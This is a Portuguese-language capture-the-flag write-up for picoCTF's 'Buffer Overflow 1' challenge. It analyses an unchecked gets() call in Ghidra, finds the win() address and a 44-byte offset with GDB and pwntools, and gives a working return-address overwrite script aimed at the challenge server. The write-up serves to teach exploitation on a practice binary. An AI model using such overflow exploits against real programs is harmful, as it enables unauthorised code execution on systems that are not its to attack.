# Write-up: Buffer Overflow 1 (picoCTF)

## Introdução

Este é o write-up do desafio de pwn Buffer Overflow 1, disponível na academy do picoCTF.

## Análise com o Ghidra

O primeiro passo foi abrir o binário no Ghidra. Na função `main`, encontrei o seguinte trecho:

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined4 main(void)

{
  __gid_t __rgid;
  
  setvbuf(_stdout,(char *)0x0,2,0);
  __rgid = getegid();
  setresgid(__rgid,__rgid,__rgid);
  puts("Please enter your string: ");
  vuln();
  return 0;
}
```

Em seguida, entrei na função `vuln`, chamada pela `main`:

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void vuln(void)

{
  uint param1;
  char local_2c [36];
  
  gets(local_2c);
  param1 = get_return_address();
  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n",param1);
  return;
}
```

Percebi que não havia nenhum tratamento para limitar a quantidade de dados que eu podia inserir no `gets`, o que caracteriza a vulnerabilidade de buffer overflow.

## Localizando o endereço da função win

Notei que, se eu inserisse uma quantidade certa de bytes de lixo seguidos pelo endereço da função `win`, poderia redirecionar a execução para ela. Para descobrir esse endereço, usei o GDB com o comando:

```
info functions win
```

O retorno foi:

```
0x080491e6  win
```

## Descobrindo o offset com padrão cíclico

Em vez de ficar ajustando o tamanho do payload na tentativa e erro, rodei o binário localmente e usei o padrão cíclico do pwntools para achar o offset exato até o endereço de retorno:

```python
from pwn import *

p = process("./vuln")

payload = cyclic(100)  # padrão maior que o buffer, só pra garantir o crash
p.sendline(payload)
p.wait()

core = p.corefile
offset = cyclic_find(core.eip)
log.info(f"Offset até o endereço de retorno: {offset}")
```

O resultado foi offset = 44.

Isso bate com o que a própria `vuln()` já deixava evidente ao chamar `get_return_address()`:

```c
undefined4 get_return_address(void)

{
  int unaff_EBP;
  
  return *(undefined4 *)(unaff_EBP + 4);
}
```

Aqui `unaff_EBP` é o valor do EBP dentro do stack frame de `vuln()` — ou seja, o endereço onde o EBP antigo (o da `main`) foi salvo na pilha, no prólogo da função (`push ebp; mov ebp, esp`). E é por isso que a conta é EBP + 4: numa chamada x86 padrão, o `CALL` empilha o endereço de retorno antes de o prólogo salvar o EBP, então a pilha fica organizada como `[EBP] = EBP salvo` e `[EBP+4] = endereço de retorno`. O retorno sempre mora logo acima do EBP salvo — não é um ajuste arbitrário de "mais 4 bytes", é simplesmente onde esse endereço fica em qualquer função que segue esse prólogo padrão. A chamada a essa função dentro do binário só serve pra mostrar, em tempo de execução, para onde o programa vai pular, o que ajuda a conferir se o endereço escrito caiu no lugar certo.

Com o offset confirmado em 44, bastava montar o payload com esse tanto de lixo seguido do endereço da `win`.

## Execução remota e obtenção da flag

Por fim, ajustei o script para se conectar remotamente ao servidor disponibilizado pela plataforma:

```python
from pwn import *
p = remote("chatelaine.cylabacademy.net", 10805)
payload = b"A" * 44 + p32(0x080491e6)
p.sendline(payload)
print(p.recvall().decode())
```

E obtive a flag.
